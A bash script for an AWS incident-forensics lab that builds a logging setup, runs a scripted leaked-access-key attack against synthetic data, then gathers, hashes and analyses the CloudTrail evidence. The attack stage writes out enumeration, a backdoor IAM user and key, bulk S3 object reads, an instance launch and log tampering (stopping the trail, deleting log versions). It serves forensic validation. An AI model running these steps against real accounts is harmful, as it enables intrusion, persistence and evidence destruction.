#!/usr/bin/env bash
# CF-DFIM laboratory validation for AWS (run in AWS CloudShell as an admin user).
#
#   ./cfdfim_lab.sh setup      # L2 readiness: forensic bucket (Object Lock), trail with
#                              #   log-file validation + S3 data events, victim data, decoy key
#   ./cfdfim_lab.sh attack     # scripted leaked-key attack (ground truth is recorded)
#   ./cfdfim_lab.sh collect    # wait >= 15 min after attack: L7 containment, L4 acquisition,
#                              #   L5 hashing, L6 analysis -> results/
#   ./cfdfim_lab.sh validate   # wait >= 2 h after attack: CloudTrail digest validation
#   ./cfdfim_lab.sh package    # zip results/ to send back
#   ./cfdfim_lab.sh cleanup    # delete everything the lab created
#
# Use a test account, never production. Expected cost is a few cents: one t3.micro
# for under an hour, a few hundred S3 data events, a few MB of storage.
# Every lab resource name starts with "cfdfim-lab" or "cfdfim-".
set -uo pipefail
STATE=./lab.env
OUT=./results
mkdir -p "$OUT"
now() { date -u +%Y-%m-%dT%H:%M:%SZ; }
log() { echo "[$(now)] $*"; }
save() { echo "$1=\"$2\"" >> "$STATE"; }
[ -f "$STATE" ] && source "$STATE"

admin_env() { unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN; }

setup() {
  rm -f "$STATE"
  REGION="${AWS_REGION:-$(aws configure get region)}"; REGION="${REGION:-us-east-1}"
  ACCT=$(aws sts get-caller-identity --query Account --output text)
  TS=$(date -u +%Y%m%d%H%M%S)
  FORENSIC="cfdfim-forensic-$ACCT-$TS"; VICTIM="cfdfim-victim-$ACCT-$TS"; TRAIL="cfdfim-lab-trail"
  for v in REGION ACCT TS FORENSIC VICTIM TRAIL; do save $v "${!v}"; done
  mk() { if [ "$REGION" = "us-east-1" ]; then aws s3api create-bucket --bucket "$1" ${2:-} >/dev/null;
         else aws s3api create-bucket --bucket "$1" --create-bucket-configuration LocationConstraint="$REGION" ${2:-} >/dev/null; fi; }
  log "L2: forensic bucket with Object Lock (GOVERNANCE, 1 day, so cleanup is possible)"
  mk "$FORENSIC" "--object-lock-enabled-for-bucket"
  aws s3api put-object-lock-configuration --bucket "$FORENSIC" --object-lock-configuration \
    '{"ObjectLockEnabled":"Enabled","Rule":{"DefaultRetention":{"Mode":"GOVERNANCE","Days":1}}}'
  TRAIL_ARN="arn:aws:cloudtrail:$REGION:$ACCT:trail/$TRAIL"; save TRAIL_ARN "$TRAIL_ARN"
  cat > /tmp/fpol.json <<EOF
{"Version":"2012-10-17","Statement":[
 {"Sid":"CTAcl","Effect":"Allow","Principal":{"Service":"cloudtrail.amazonaws.com"},"Action":"s3:GetBucketAcl",
  "Resource":"arn:aws:s3:::$FORENSIC","Condition":{"StringEquals":{"aws:SourceArn":"$TRAIL_ARN"}}},
 {"Sid":"CTWrite","Effect":"Allow","Principal":{"Service":"cloudtrail.amazonaws.com"},"Action":"s3:PutObject",
  "Resource":"arn:aws:s3:::$FORENSIC/AWSLogs/$ACCT/*",
  "Condition":{"StringEquals":{"s3:x-amz-acl":"bucket-owner-full-control","aws:SourceArn":"$TRAIL_ARN"}}}]}
EOF
  aws s3api put-bucket-policy --bucket "$FORENSIC" --policy file:///tmp/fpol.json
  log "L2: victim bucket with 200 synthetic customer records (fake data)"
  mk "$VICTIM"
  mkdir -p /tmp/victim/customers
  python3 - <<'PY'
import random, json
r = random.Random(7)
for i in range(200):
    rec = {"id": i, "name": f"Customer {i:03d}", "phone": f"05{r.randrange(10**8):08d}", "city": r.choice(["Riyadh","Jeddah","Dammam"])}
    open(f"/tmp/victim/customers/rec{i:03d}.json", "w").write(json.dumps(rec))
PY
  aws s3 cp /tmp/victim "s3://$VICTIM/" --recursive --quiet
  log "L2: trail (multi-region, log-file validation) + S3 data events on the victim bucket"
  aws cloudtrail create-trail --name "$TRAIL" --s3-bucket-name "$FORENSIC" --is-multi-region-trail \
    --enable-log-file-validation >/dev/null
  aws cloudtrail put-event-selectors --trail-name "$TRAIL" --advanced-event-selectors \
    "[{\"Name\":\"mgmt\",\"FieldSelectors\":[{\"Field\":\"eventCategory\",\"Equals\":[\"Management\"]}]},
      {\"Name\":\"victim-data\",\"FieldSelectors\":[{\"Field\":\"eventCategory\",\"Equals\":[\"Data\"]},
       {\"Field\":\"resources.type\",\"Equals\":[\"AWS::S3::Object\"]},
       {\"Field\":\"resources.ARN\",\"StartsWith\":[\"arn:aws:s3:::$VICTIM/\"]}]}]" >/dev/null
  aws cloudtrail start-logging --name "$TRAIL"
  log "Decoy 'leaked' identity, capped by a permissions boundary"
  AMI=$(aws ssm get-parameter --name /aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64 \
        --query Parameter.Value --output text); save AMI "$AMI"
  cat > /tmp/labpol.json <<EOF
{"Version":"2012-10-17","Statement":[
 {"Effect":"Allow","Action":["sts:GetCallerIdentity","s3:ListAllMyBuckets","ec2:Describe*","iam:ListUsers",
   "iam:ListRoles","cloudtrail:DescribeTrails"],"Resource":"*"},
 {"Effect":"Allow","Action":["s3:ListBucket","s3:GetObject"],"Resource":["arn:aws:s3:::$VICTIM","arn:aws:s3:::$VICTIM/*"]},
 {"Effect":"Allow","Action":["s3:ListBucket","s3:ListBucketVersions","s3:DeleteObject","s3:DeleteObjectVersion"],
   "Resource":["arn:aws:s3:::$FORENSIC","arn:aws:s3:::$FORENSIC/*"]},
 {"Effect":"Allow","Action":["iam:CreateUser","iam:PutUserPolicy","iam:CreateAccessKey","iam:GetUser"],
   "Resource":"arn:aws:iam::$ACCT:user/cfdfim-lab/*",
   "Condition":{"StringEqualsIfExists":{"iam:PermissionsBoundary":"arn:aws:iam::$ACCT:policy/cfdfim-lab-boundary"}}},
 {"Effect":"Allow","Action":["ec2:RunInstances","ec2:CreateTags"],"Resource":"*",
   "Condition":{"StringEqualsIfExists":{"ec2:InstanceType":["t3.micro","t2.micro"]}}},
 {"Effect":"Allow","Action":["cloudtrail:StopLogging"],"Resource":"$TRAIL_ARN"}]}
EOF
  BOUND=$(aws iam create-policy --policy-name cfdfim-lab-boundary --policy-document file:///tmp/labpol.json \
          --query Policy.Arn --output text); save BOUND "$BOUND"
  aws iam create-user --user-name cfdfim-lab-leaked --path /cfdfim-lab/ --permissions-boundary "$BOUND" >/dev/null
  aws iam put-user-policy --user-name cfdfim-lab-leaked --policy-name lab --policy-document file:///tmp/labpol.json
  read -r LK LS < <(aws iam create-access-key --user-name cfdfim-lab-leaked \
                    --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text)
  save LEAKED_KEY "$LK"; save LEAKED_SECRET "$LS"
  log "Setup done. Wait 2-3 minutes for the key to propagate, then run: $0 attack"
}

attack() {
  GT="$OUT/ground_truth.jsonl"; : > "$GT"
  step() { # phase action key cmd...
    local ph=$1 act=$2 key=$3; shift 3
    local t; t=$(now); "$@" >/tmp/out.txt 2>&1; local rc=$?
    echo "{\"time\":\"$t\",\"phase\":\"$ph\",\"action\":\"$act\",\"key\":\"$key\",\"rc\":$rc}" >> "$GT"
    return $rc; }
  export AWS_ACCESS_KEY_ID="$LEAKED_KEY" AWS_SECRET_ACCESS_KEY="$LEAKED_SECRET"; unset AWS_SESSION_TOKEN
  save ATTACK_START "$(now)"
  log "Phase 1: enumeration with the leaked key"
  step enumeration GetCallerIdentity "$LEAKED_KEY" aws sts get-caller-identity
  step enumeration ListBuckets "$LEAKED_KEY" aws s3api list-buckets
  step enumeration ListUsers "$LEAKED_KEY" aws iam list-users
  step enumeration DescribeInstances "$LEAKED_KEY" aws ec2 describe-instances
  step enumeration DescribeTrails "$LEAKED_KEY" aws cloudtrail describe-trails
  log "Phase 2: persistence (backdoor user + key)"
  step persistence CreateUser "$LEAKED_KEY" aws iam create-user --user-name cfdfim-lab-backdoor \
       --path /cfdfim-lab/ --permissions-boundary "$BOUND"
  step persistence PutUserPolicy "$LEAKED_KEY" aws iam put-user-policy --user-name cfdfim-lab-backdoor \
       --policy-name lab --policy-document file:///tmp/labpol.json
  read -r BK BS < <(aws iam create-access-key --user-name cfdfim-lab-backdoor \
                    --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text)
  echo "{\"time\":\"$(now)\",\"phase\":\"persistence\",\"action\":\"CreateAccessKey\",\"key\":\"$LEAKED_KEY\",\"rc\":0}" >> "$GT"
  save BACKDOOR_KEY "$BK"; save BACKDOOR_SECRET "$BS"
  log "Phase 3: exfiltration of 120 of 200 records (72 with leaked key, 48 with backdoor key)"
  mkdir -p /tmp/stolen
  python3 -c "import random;r=random.Random(11);print('\n'.join(f'customers/rec{i:03d}.json' for i in sorted(r.sample(range(200),120))))" > "$OUT/stolen_objects.txt"
  sleep 15
  n=0
  while read -r obj; do
    if [ $n -lt 72 ]; then k="$LEAKED_KEY"; export AWS_ACCESS_KEY_ID="$LEAKED_KEY" AWS_SECRET_ACCESS_KEY="$LEAKED_SECRET"
    else k="$BK"; export AWS_ACCESS_KEY_ID="$BK" AWS_SECRET_ACCESS_KEY="$BS"; fi
    step exfiltration "GetObject:$obj" "$k" aws s3api get-object --bucket "$VICTIM" --key "$obj" /tmp/stolen/x.json
    n=$((n+1))
  done < "$OUT/stolen_objects.txt"
  export AWS_ACCESS_KEY_ID="$BK" AWS_SECRET_ACCESS_KEY="$BS"
  log "Phase 4: resource hijacking (one t3.micro as a stand-in for GPU miners)"
  step hijacking RunInstances "$BK" aws ec2 run-instances --image-id "$AMI" --instance-type t3.micro \
       --count 1 --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=cfdfim-lab-miner}]'
  IID=$(python3 -c "import json;print(json.load(open('/tmp/out.txt'))['Instances'][0]['InstanceId'])" 2>/dev/null || true)
  save INSTANCE_ID "${IID:-none}"
  log "Waiting 7 minutes so CloudTrail delivers the first log files to the forensic bucket"
  sleep 420
  log "Phase 5: anti-forensics (stop logging, try to delete delivered log objects)"
  step anti-forensics StopLogging "$BK" aws cloudtrail stop-logging --name "$TRAIL_ARN"
  aws s3api list-object-versions --bucket "$FORENSIC" --prefix AWSLogs/ --max-items 5 \
     --query 'Versions[].[Key,VersionId]' --output text 2>/dev/null | while read -r k v; do
       [ -z "$k" ] || [ "$k" = "None" ] && continue
       step anti-forensics "DeleteObjectVersion:$k" "$BK" aws s3api delete-object --bucket "$FORENSIC" --key "$k" --version-id "$v"
     done
  admin_env
  save ATTACK_END "$(now)"
  log "L7 (response): admin restarts logging"
  aws cloudtrail start-logging --name "$TRAIL"
  log "Attack finished. Wait at least 15 minutes, then run: $0 collect"
}

collect() {
  admin_env
  save COLLECT_START "$(now)"
  log "L7 containment: deactivate both keys"
  aws iam update-access-key --user-name cfdfim-lab-leaked --access-key-id "$LEAKED_KEY" --status Inactive || true
  aws iam update-access-key --user-name cfdfim-lab-backdoor --access-key-id "$BACKDOOR_KEY" --status Inactive || true
  if [ "${INSTANCE_ID:-none}" != "none" ]; then
    log "L4: snapshot the miner's root volume before terminating it"
    VOL=$(aws ec2 describe-instances --instance-ids "$INSTANCE_ID" \
          --query 'Reservations[0].Instances[0].BlockDeviceMappings[0].Ebs.VolumeId' --output text)
    SNAP=$(aws ec2 create-snapshot --volume-id "$VOL" --description "cfdfim-lab evidence $INSTANCE_ID" \
           --query SnapshotId --output text); save SNAPSHOT_ID "$SNAP"
    aws ec2 wait snapshot-completed --snapshot-ids "$SNAP" || true
    aws ec2 terminate-instances --instance-ids "$INSTANCE_ID" >/dev/null
    echo "{\"snapshot\":\"$SNAP\",\"volume\":\"$VOL\",\"instance\":\"$INSTANCE_ID\",\"time\":\"$(now)\"}" > "$OUT/snapshot.json"
  fi
  log "L4: export trail log files from the forensic account (with S3 delivery times)"
  mkdir -p evidence
  aws s3api list-objects-v2 --bucket "$FORENSIC" --prefix "AWSLogs/$ACCT/CloudTrail/" \
      --query 'Contents[].[Key,LastModified]' --output text > "$OUT/delivered_objects.tsv"
  aws s3 sync "s3://$FORENSIC/AWSLogs/$ACCT/CloudTrail/" evidence/ --quiet
  log "L4: CloudTrail event history for the leaked key (management events only)"
  aws cloudtrail lookup-events --lookup-attributes AttributeKey=AccessKeyId,AttributeValue="$LEAKED_KEY" \
      --max-results 50 > "$OUT/event_history_leaked_key.json"
  log "L5: SHA-256 hash register"
  echo "file,sha256,acquired_utc" > "$OUT/hash_register.csv"
  find evidence -type f | sort | while read -r f; do
    echo "$f,$(sha256sum "$f" | cut -d' ' -f1),$(now)" >> "$OUT/hash_register.csv"; done
  aws s3 cp "$OUT/hash_register.csv" "s3://$FORENSIC/case/hash_register.csv" --quiet || true
  log "L6: analysis"
  python3 - "$LEAKED_KEY" "$VICTIM" "$OUT" <<'PY'
import gzip, json, glob, sys, csv, datetime as dt
leaked, victim, out = sys.argv[1], sys.argv[2], sys.argv[3]
deliv = {}
for line in open(f"{out}/delivered_objects.tsv"):
    p = line.rstrip("\n").split("\t")
    if len(p) == 2: deliv[p[0].split("/CloudTrail/")[-1]] = p[1]
recs = []
for f in glob.glob("evidence/**/*.json.gz", recursive=True):
    rel = f[len("evidence/"):]
    for r in json.load(gzip.open(f)).get("Records", []):
        r["_file"] = rel; r["_delivered"] = deliv.get(rel); recs.append(r)
def kid(r): return (r.get("userIdentity") or {}).get("accessKeyId")
keys, frontier = {leaked}, [leaked]
while frontier:                       # identity pivoting
    k = frontier.pop()
    for r in recs:
        if kid(r) == k and r.get("eventName") == "CreateAccessKey" and not r.get("errorCode"):
            nk = ((r.get("responseElements") or {}).get("accessKey") or {}).get("accessKeyId")
            if nk and nk not in keys: keys.add(nk); frontier.append(nk)
found = sorted([r for r in recs if kid(r) in keys], key=lambda r: r["eventTime"])
gt = [json.loads(l) for l in open(f"{out}/ground_truth.jsonl")]
stolen = set(open(f"{out}/stolen_objects.txt").read().split())
read_objs = {(r.get("requestParameters") or {}).get("key") for r in found
             if r.get("eventName") == "GetObject" and (r.get("requestParameters") or {}).get("bucketName") == victim}
read_objs.discard(None)
def t(s): return dt.datetime.fromisoformat(s.replace("Z", "+00:00"))
lat = []
for r in found:
    if r.get("_delivered"):
        lat.append((t(r["_delivered"]) - t(r["eventTime"])).total_seconds())
lat.sort()
gt_ok = [g for g in gt if g["rc"] == 0]
names_found = [r["eventName"] for r in found]
phases = {}
for g in gt_ok:
    a = g["action"].split(":")[0]
    phases.setdefault(g["phase"], [0, 0]); phases[g["phase"]][0] += 1
    if a in names_found: phases[g["phase"]][1] += 1
res = {
  "records_total": len(recs), "keys_identified": sorted(keys), "events_attributed": len(found),
  "ground_truth_successful_actions": len(gt_ok),
  "ground_truth_failed_actions": [g["action"] for g in gt if g["rc"] != 0],
  "phase_coverage": {p: {"actions": v[0], "matched_by_event_name": v[1]} for p, v in phases.items()},
  "stolen_objects": len(stolen), "objects_read_in_logs": len(read_objs),
  "scope_recall": round(len(read_objs & stolen) / len(stolen), 4) if stolen else None,
  "scope_precision": round(len(read_objs & stolen) / len(read_objs), 4) if read_objs else None,
  "delivery_latency_s": {"n": len(lat), "median": lat[len(lat)//2] if lat else None,
                         "p95": lat[int(0.95*(len(lat)-1))] if lat else None, "max": lat[-1] if lat else None},
}
json.dump(res, open(f"{out}/analysis.json", "w"), indent=1)
with open(f"{out}/timeline.csv", "w", newline="") as fh:
    w = csv.writer(fh); w.writerow(["eventTime", "eventName", "accessKeyId", "sourceIP", "errorCode", "resource", "log_file"])
    for r in found:
        w.writerow([r["eventTime"], r["eventName"], kid(r), r.get("sourceIPAddress"), r.get("errorCode", ""),
                    json.dumps(r.get("requestParameters"))[:120], r["_file"]])
print(json.dumps(res, indent=1))
PY
  save COLLECT_END "$(now)"
  log "Collect done. Run '$0 validate' at least 2 hours after the attack, then '$0 package'."
}

validate() {
  admin_env
  log "L5: CloudTrail log-file integrity validation (digest chain)"
  aws cloudtrail validate-logs --trail-arn "$TRAIL_ARN" --start-time "$ATTACK_START" --verbose \
      > "$OUT/validate_logs.txt" 2>&1
  tail -n 15 "$OUT/validate_logs.txt"
  log "L5: re-hash the local evidence and compare with the register"
  python3 - "$OUT" <<'PY'
import csv, hashlib, sys
out = sys.argv[1]; bad = 0; n = 0
for row in csv.DictReader(open(f"{out}/hash_register.csv")):
    n += 1
    if hashlib.sha256(open(row["file"], "rb").read()).hexdigest() != row["sha256"]: bad += 1
open(f"{out}/rehash.txt", "w").write(f"files={n} mismatches={bad}\n"); print(f"files={n} mismatches={bad}")
PY
}

package() {
  cp "$STATE" "$OUT/lab_env_public.txt" 2>/dev/null
  sed -i '/SECRET/d' "$OUT/lab_env_public.txt" 2>/dev/null
  zip -qr cfdfim_lab_results.zip "$OUT"
  log "Created cfdfim_lab_results.zip (no secret keys inside). Download it via CloudShell Actions > Download file."
}

cleanup() {
  admin_env
  log "Cleanup"
  aws cloudtrail delete-trail --name "$TRAIL" 2>/dev/null
  [ "${INSTANCE_ID:-none}" != "none" ] && aws ec2 terminate-instances --instance-ids "$INSTANCE_ID" >/dev/null 2>&1
  [ -n "${SNAPSHOT_ID:-}" ] && aws ec2 delete-snapshot --snapshot-id "$SNAPSHOT_ID" 2>/dev/null
  for u in cfdfim-lab-backdoor cfdfim-lab-leaked; do
    for k in $(aws iam list-access-keys --user-name $u --query 'AccessKeyMetadata[].AccessKeyId' --output text 2>/dev/null); do
      aws iam delete-access-key --user-name $u --access-key-id "$k"; done
    aws iam delete-user-policy --user-name $u --policy-name lab 2>/dev/null
    aws iam delete-user-permissions-boundary --user-name $u 2>/dev/null
    aws iam delete-user --user-name $u 2>/dev/null
  done
  aws iam delete-policy --policy-arn "$BOUND" 2>/dev/null
  aws s3 rb "s3://$VICTIM" --force >/dev/null 2>&1
  python3 - "$FORENSIC" <<'PY'
import json, subprocess, sys
b = sys.argv[1]
while True:
    r = json.loads(subprocess.run(["aws","s3api","list-object-versions","--bucket",b,"--max-items","500"],
                                  capture_output=True, text=True).stdout or "{}")
    objs = [{"Key": o["Key"], "VersionId": o["VersionId"]} for o in r.get("Versions", []) + r.get("DeleteMarkers", [])]
    if not objs: break
    subprocess.run(["aws","s3api","delete-objects","--bucket",b,"--bypass-governance-retention",
                    "--delete",json.dumps({"Objects": objs[:500]})], capture_output=True)
subprocess.run(["aws","s3api","delete-bucket","--bucket",b])
PY
  log "Cleanup finished. Check the IAM, S3, EC2 and CloudTrail consoles for anything named cfdfim-*."
}

case "${1:-}" in
  setup|attack|collect|validate|package|cleanup) "$1" ;;
  *) echo "usage: $0 {setup|attack|collect|validate|package|cleanup}"; exit 1 ;;
esac
